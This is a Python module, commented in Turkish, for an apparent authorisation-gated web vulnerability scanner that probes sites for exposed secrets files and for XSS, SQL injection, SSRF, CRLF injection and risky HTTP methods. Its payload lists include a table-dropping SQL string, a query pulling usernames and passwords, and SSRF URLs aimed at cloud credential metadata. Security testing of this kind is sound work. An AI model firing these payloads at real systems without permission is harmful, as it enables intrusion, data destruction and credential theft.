import concurrent.futures
from dataclasses import dataclass, field
from typing import Callable
from urllib.parse import quote, urljoin

import requests
import urllib3

from core.authorization import authorize_scan
from core.cancellation import CancellationToken
from core.config import APP_USER_AGENT, DEFAULT_RATE_LIMIT, MAX_RESPONSE_BYTES, get_logger

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

log = get_logger("web")

SESSION = requests.Session()
SESSION.headers.update({"User-Agent": APP_USER_AGENT})

COMMON_DIRS = [
    # Yönetim panelleri
    "admin", "administrator", "login", "dashboard", "wp-admin", "phpmyadmin",
    "cpanel", "webmail", "manage", "management", "panel", "control",
    "admin/login", "administrator/login", "user/login",
    # Yedek / hassas dosyalar
    "backup", "backup.zip", "backup.tar.gz", "backup.sql", "db.sql", "database.sql",
    ".env", ".env.backup", ".env.local", ".env.production",
    ".git", ".git/config", ".git/HEAD", ".gitignore",
    ".svn", ".svn/entries", ".hg",
    ".htaccess", ".htpasswd", ".DS_Store",
    "config.php", "config.yml", "config.json", "config.xml", "config.bak",
    "settings.py", "settings.pyc", "web.config", "application.yml", "application.properties",
    "composer.json", "composer.lock", "Gemfile", "Gemfile.lock",
    "wp-config.php", "wp-config.php.bak", "wp-config.php.old",
    "database.yml", "secrets.yml", "credentials.xml",
    # Yükleme / statik
    "uploads", "upload", "files", "static", "assets", "images", "media",
    "tmp", "temp", "cache", "log", "logs",
    # API
    "api", "api/v1", "api/v2", "api/v3", "v1", "v2", "v3",
    "graphql", "graphiql", "api-docs", "swagger", "swagger-ui",
    "swagger.json", "openapi.json", "swagger/v1/swagger.json",
    "api/docs", "api/swagger", "api/health", "api/status",
    # Java/Spring
    "actuator", "actuator/health", "actuator/env", "actuator/mappings",
    "actuator/metrics", "actuator/beans", "actuator/logfile",
    "actuator/configprops", "actuator/heapdump", "actuator/threaddump",
    "actuator/jolokia", "actuator/httptrace",
    # Node/Express
    "node_modules", "package.json", "package-lock.json", "yarn.lock",
    # Genel
    "console", "shell", "manager", "status", "health", "info",
    "metrics", "test", "dev", "debug", "trace", "error",
    "robots.txt", "sitemap.xml", "crossdomain.xml", "security.txt",
    ".well-known/security.txt", ".well-known/openid-configuration",
    "humans.txt", "favicon.ico",
    # WordPress
    "wp-content", "wp-includes", "wp-login.php", "xmlrpc.php",
    "wp-json", "wp-json/wp/v2/users", "wp-cron.php",
    "wp-content/debug.log", "wp-content/uploads",
    # Diğer CMS
    "joomla", "drupal", "magento", "prestashop",
    "administrator/index.php", "sites/default/settings.php",
    # Monitoring
    "prometheus", "prometheus/targets", "grafana", "kibana",
    "jenkins", "jenkins/login", "sonarqube",
    "portainer", "phusion-passenger-status",
    # Veritabanı yönetim
    "phpmyadmin", "adminer", "adminer.php", "pgadmin", "mongoexpress",
    # CI/CD
    ".github", ".gitlab-ci.yml", "Jenkinsfile", "Dockerfile", "docker-compose.yml",
    ".circleci/config.yml", ".travis.yml",
    # Hata sayfaları
    "server-status", "server-info", "error_log", "access_log",
    "elmah.axd", "trace.axd",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    '"><script>alert(1)</script>',
    "javascript:alert(1)",
    "<img src=x onerror=alert(1)>",
    "'><img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<svg/onload=alert(1)>",
    "';alert(1)//",
    '";alert(1)//',
    "<body onload=alert(1)>",
    "{{7*7}}",
    "${7*7}",
    "#{7*7}",
    "<details open ontoggle=alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    '"><svg onload=alert(1)>',
    "'-alert(1)-'",
    "\\'-alert(1)//",
]

SQLI_PAYLOADS = [
    "'", '"', "' OR '1'='1", "' OR 1=1--", '" OR "1"="1',
    "1; DROP TABLE users--", "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "1 AND 1=1", "1 AND 1=2",
    "' AND SLEEP(3)--",
    "1; WAITFOR DELAY '0:0:3'--",
    "' AND 1=CONVERT(int,@@version)--",
    "admin'--", "' OR 'x'='x",
    "1' ORDER BY 1--",
    "1' ORDER BY 10--",
    "') OR ('1'='1",
    "1 OR 1=1#",
    "' UNION SELECT username,password FROM users--",
]

SQLI_ERRORS = [
    "sql syntax", "mysql_fetch", "ora-01756", "sqlite_error",
    "pg_query", "syntax error", "unclosed quotation",
    "microsoft sql", "odbc driver", "jdbc error",
    "mysql_num_rows", "mysql_connect", "mysqli_",
    "pg_connect", "pg_exec", "sqlstate",
    "ora-00933", "ora-06512", "oracle error",
    "sqlite3.", "sqlite_", "near \"",
    "sql server", "mssql_query",
]

# SSRF payload'ları
SSRF_PAYLOADS = [
    "http://127.0.0.1",
    "http://localhost",
    "http://[::1]",
    "http://0.0.0.0",
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://100.100.100.200/latest/meta-data/",
    "http://2130706433",  # 127.0.0.1 decimal
    "http://0x7f000001",  # 127.0.0.1 hex
    "http://017700000001",  # 127.0.0.1 octal
]

SSRF_PARAMS = ["url", "uri", "path", "link", "src", "source", "dest",
               "redirect", "target", "proxy", "fetch", "load", "callback",
               "next", "return", "image", "img", "file"]

# Header injection payload'ları
HEADER_INJECTION_PAYLOADS = [
    "test\r\nX-Injected: true",
    "test%0d%0aX-Injected: true",
    "test\r\nSet-Cookie: hacked=1",
    "test%0d%0aSet-Cookie: hacked=1",
]


@dataclass
class WebFinding:
    type: str           # dir_found | xss | sqli | info_leak | ssrf | header_injection | crlf
    severity: str
    url: str
    detail: str
    status_code: int = 0


@dataclass
class WebScanResult:
    base_url: str
    findings: list[WebFinding] = field(default_factory=list)
    duration_s: float = 0.0
    error: str = ""
    cancelled: bool = False


# Hassas yollar için gövdede aranacak imza — 200 dönse bile imza yoksa kritik sayılmaz
SENSITIVE_SIGNATURES = {
    ".git/config": "[core]",
    ".git/HEAD": "ref:",
    "wp-config": "DB_PASSWORD",
    ".env": "DB_",
    ".htpasswd": ":",
    "secrets.yml": ":",
    "credentials": "=",
    "actuator/heapdump": "JAVA PROFILE",
}
PUBLIC_FILES = ("robots.txt", "sitemap.xml", "security.txt", "crossdomain.xml")


def _probe_baseline(base: str) -> tuple[int, int] | None:
    """Var olmayan bir yolun cevabı — site her yolu aynı sayfayla karşılıyorsa (catch-all / WAF) bulgu üretme."""
    try:
        r = SESSION.get(urljoin(base.rstrip("/") + "/", "pt-probe-7f3a9c1e"),
                        timeout=4, verify=False, allow_redirects=False)
        return r.status_code, len(r.content)
    except Exception:
        return None


def _check_dir(base: str, path: str, baseline: tuple[int, int] | None = None,
                rate_limit: float = 0.0) -> WebFinding | None:
    if rate_limit > 0:
        import time as _time
        _time.sleep(rate_limit)
    url = urljoin(base.rstrip("/") + "/", path)
    try:
        r = SESSION.get(url, timeout=4, verify=False, allow_redirects=False)
    except Exception:
        return None
    if r.status_code not in (200, 301, 302, 401, 403):
        return None
    if baseline and r.status_code == baseline[0] and abs(len(r.content) - baseline[1]) < 50:
        return None

    sig = next((s for k, s in SENSITIVE_SIGNATURES.items() if k in path), None)
    if path in PUBLIC_FILES:
        sev = "info"
    elif r.status_code == 200:
        sev = ("critical" if sig in r.text else "info") if sig else "medium"
    elif r.status_code in (301, 302):
        sev = "low"
    else:  # 401/403: var olabilir ama içeriği göremiyoruz, kanıt yok
        sev = "info"
    return WebFinding(
        type="dir_found",
        severity=sev,
        url=url,
        detail=f"HTTP {r.status_code} — {len(r.content)} byte",
        status_code=r.status_code
    )


def _check_xss(base: str, params: list[str]) -> list[WebFinding]:
    findings = []
    for param in params:
        for payload in XSS_PAYLOADS:
            url = f"{base}?{param}={quote(payload)}"
            try:
                r = SESSION.get(url, timeout=4, verify=False)
                if payload.lower() in r.text.lower():
                    findings.append(WebFinding(
                        type="xss",
                        severity="high",
                        url=url,
                        detail=f"Parametre '{param}' XSS payload yansıttı: {payload[:40]}",
                        status_code=r.status_code
                    ))
                    break
            except Exception:
                pass
    return findings


def _check_sqli(base: str, params: list[str]) -> list[WebFinding]:
    findings = []
    for param in params:
        for payload in SQLI_PAYLOADS:
            url = f"{base}?{param}={quote(payload)}"
            try:
                r = SESSION.get(url, timeout=4, verify=False)
                text = r.text.lower()
                for err in SQLI_ERRORS:
                    if err in text:
                        findings.append(WebFinding(
                            type="sqli",
                            severity="critical",
                            url=url,
                            detail=f"SQL hatası tespit edildi: '{err}' — parametre: '{param}'",
                            status_code=r.status_code
                        ))
                        break
            except Exception:
                pass
    return findings


def _check_ssrf(base: str, progress_cb: Callable[[str], None] | None = None) -> list[WebFinding]:
    """
    SSRF kontrolü — baseline karşılaştırmalı.
    Site parametreyi yoksayıp aynı sayfayı dönüyorsa (ör. WordPress), bulgu üretmez.
    Yalnızca metadata/dosya içeriği gibi KESİN göstergeler + baseline'dan farklı yanıtta rapor eder.
    """
    findings = []

    # Baseline — parametresiz normal cevap
    try:
        baseline = SESSION.get(base, timeout=5, verify=False)
        baseline_body = baseline.text.lower()
        baseline_len = len(baseline.text)
    except Exception:
        return findings

    # Rastgele parametre kontrolü: site parametreyi yok sayıyor mu?
    try:
        probe = SESSION.get(f"{base}?pt_probe_zxc=1", timeout=5, verify=False)
        param_ignored = abs(len(probe.text) - baseline_len) < 50
    except Exception:
        param_ignored = False

    if param_ignored:
        # Site parametreyi yoksayıyor — SSRF testi anlamsız, atla
        if progress_cb:
            progress_cb("SSRF: site parametre yoksayıyor, kontrol atlandı")
        return findings

    # Yalnızca gerçek dış/iç kaynaktan gelmesi mümkün olan KESİN göstergeler
    # (WordPress'in ana sayfasında bulunabilen 'google', 'localhost' gibi kelimeler KALDIRILDI)
    strict_indicators = [
        "ami-id", "instance-id", "iam/security-credentials",  # AWS metadata
        "computemetadata/v1", "project/project-id",            # GCP metadata
        "root:x:0:0:",                                          # /etc/passwd
        "<?xml version", "<Response><Metadata>",                # Alibaba/Azure metadata
    ]

    for param in SSRF_PARAMS:
        for payload in SSRF_PAYLOADS:
            url = f"{base}?{param}={quote(payload)}"
            try:
                r = SESSION.get(url, timeout=5, verify=False)
                body = r.text.lower()
                # Yanıt baseline'dan farklı mı?
                size_diff = abs(len(r.text) - baseline_len) > 50
                for ind in strict_indicators:
                    if ind.lower() in body and ind.lower() not in baseline_body and r.status_code == 200 and size_diff:
                        findings.append(WebFinding(
                            type="ssrf",
                            severity="critical",
                            url=url,
                            detail=f"SSRF tespit edildi — parametre: '{param}', kesin gösterge: '{ind}'",
                            status_code=r.status_code
                        ))
                        if progress_cb:
                            progress_cb(f"SSRF BULUNDU: {param}={payload[:30]}")
                        break
            except Exception:
                pass
    return findings


def _check_header_injection(base: str) -> list[WebFinding]:
    findings = []
    test_params = ["host", "redirect", "url", "callback", "next"]
    for param in test_params:
        for payload in HEADER_INJECTION_PAYLOADS:
            url = f"{base}?{param}={quote(payload)}"
            try:
                r = SESSION.get(url, timeout=4, verify=False)
                if "x-injected" in {k.lower() for k in r.headers}:
                    findings.append(WebFinding(
                        type="header_injection",
                        severity="high",
                        url=url,
                        detail=f"HTTP Header Injection — parametre: '{param}'",
                        status_code=r.status_code
                    ))
                    break
                if "hacked=1" in r.headers.get("Set-Cookie", ""):
                    findings.append(WebFinding(
                        type="crlf",
                        severity="high",
                        url=url,
                        detail=f"CRLF Injection — parametre: '{param}', cookie enjekte edildi",
                        status_code=r.status_code
                    ))
                    break
            except Exception:
                pass
    return findings


def _check_verb_tampering(base: str) -> list[WebFinding]:
    findings = []
    unusual_methods = ["PUT", "DELETE", "PATCH", "TRACE", "CONNECT"]
    for method in unusual_methods:
        try:
            r = SESSION.request(method, base, timeout=4, verify=False)
            if method == "TRACE" and r.status_code == 200 and "TRACE" in r.text:
                findings.append(WebFinding(
                    type="info_leak",
                    severity="medium",
                    url=base,
                    detail="TRACE metodu aktif — XST (Cross-Site Tracing) riski",
                    status_code=r.status_code
                ))
            elif method in ("PUT", "DELETE") and r.status_code in (200, 201, 204):
                findings.append(WebFinding(
                    type="info_leak",
                    severity="high",
                    url=base,
                    detail=f"HTTP {method} metodu kabul ediliyor (HTTP {r.status_code})",
                    status_code=r.status_code
                ))
        except Exception:
            pass
    return findings


def scan_web(
    base_url: str,
    check_dirs: bool = True,
    check_xss: bool = True,
    check_sqli: bool = True,
    check_ssrf: bool = True,
    check_headers: bool = True,
    params: list[str] | None = None,
    rate_limit: float = DEFAULT_RATE_LIMIT,
    progress_cb: Callable[[str], None] | None = None,
    cancel_token: CancellationToken | None = None,
) -> WebScanResult:
    import time

    token = cancel_token or CancellationToken()
    result = WebScanResult(base_url=base_url)
    t_start = time.perf_counter()

    if not base_url.startswith("http"):
        base_url = "http://" + base_url
        result.base_url = base_url

    ok, msg = authorize_scan("web_scan", base_url)
    if not ok:
        result.error = msg
        return result

    try:
        r = SESSION.get(base_url, timeout=5, verify=False)
    except Exception as e:
        result.error = str(e)
        return result

    if token.is_cancelled:
        result.cancelled = True
        return result

    for h in ["Server", "X-Powered-By", "X-AspNet-Version", "X-AspNetMvc-Version",
              "X-Generator", "X-Drupal-Cache", "X-Pingback"]:
        if h in r.headers:
            result.findings.append(WebFinding(
                type="info_leak",
                severity="info",
                url=base_url,
                detail=f"{h}: {r.headers[h]}"
            ))

    import re
    comments = re.findall(r'<!--(.*?)-->', r.text[:MAX_RESPONSE_BYTES], re.DOTALL)
    for comment in comments[:10]:
        comment_lower = comment.lower()
        if any(kw in comment_lower for kw in ["password", "secret", "api_key", "token",
                                                "todo", "fixme", "hack", "bug",
                                                "admin", "credentials", "internal"]):
            result.findings.append(WebFinding(
                type="info_leak",
                severity="medium",
                url=base_url,
                detail=f"Hassas HTML yorumu: {comment.strip()[:80]}",
            ))

    if check_dirs and not token.is_cancelled:
        if progress_cb:
            progress_cb(f"Dizin taraması başladı ({len(COMMON_DIRS)} yol)...")
        baseline = _probe_baseline(base_url)
        dir_workers = 30 if rate_limit <= 0 else max(1, min(30, int(1 / rate_limit) or 1))
        with concurrent.futures.ThreadPoolExecutor(max_workers=dir_workers) as pool:
            futs = {pool.submit(_check_dir, base_url, d, baseline, rate_limit): d for d in COMMON_DIRS}
            for fut in concurrent.futures.as_completed(futs):
                if token.is_cancelled:
                    result.cancelled = True
                    break
                f = fut.result()
                if f:
                    result.findings.append(f)
                    if progress_cb:
                        progress_cb(f"Bulundu: {f.url} ({f.detail})")

    test_params = params or ["id", "q", "search", "page", "user", "input", "query",
                              "name", "email", "url", "redirect", "file", "path",
                              "action", "type", "category", "lang", "view"]

    if check_xss and not token.is_cancelled:
        if progress_cb:
            progress_cb("XSS kontrol ediliyor...")
        result.findings.extend(_check_xss(base_url, test_params))

    if check_sqli and not token.is_cancelled:
        if progress_cb:
            progress_cb("SQL Injection kontrol ediliyor...")
        result.findings.extend(_check_sqli(base_url, test_params))

    if check_ssrf and not token.is_cancelled:
        if progress_cb:
            progress_cb("SSRF kontrol ediliyor...")
        result.findings.extend(_check_ssrf(base_url, progress_cb))

    if check_headers and not token.is_cancelled:
        if progress_cb:
            progress_cb("Header Injection kontrol ediliyor...")
        result.findings.extend(_check_header_injection(base_url))

    if not token.is_cancelled:
        if progress_cb:
            progress_cb("HTTP metot kontrolü yapılıyor...")
        result.findings.extend(_check_verb_tampering(base_url))

    if token.is_cancelled:
        result.cancelled = True

    sev_order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
    result.findings.sort(key=lambda f: sev_order.get(f.severity, 5))
    result.duration_s = round(time.perf_counter() - t_start, 2)
    if progress_cb:
        msg = "Web taraması iptal edildi" if result.cancelled else f"Web taraması tamamlandı — {len(result.findings)} bulgu"
        progress_cb(msg)
    return result
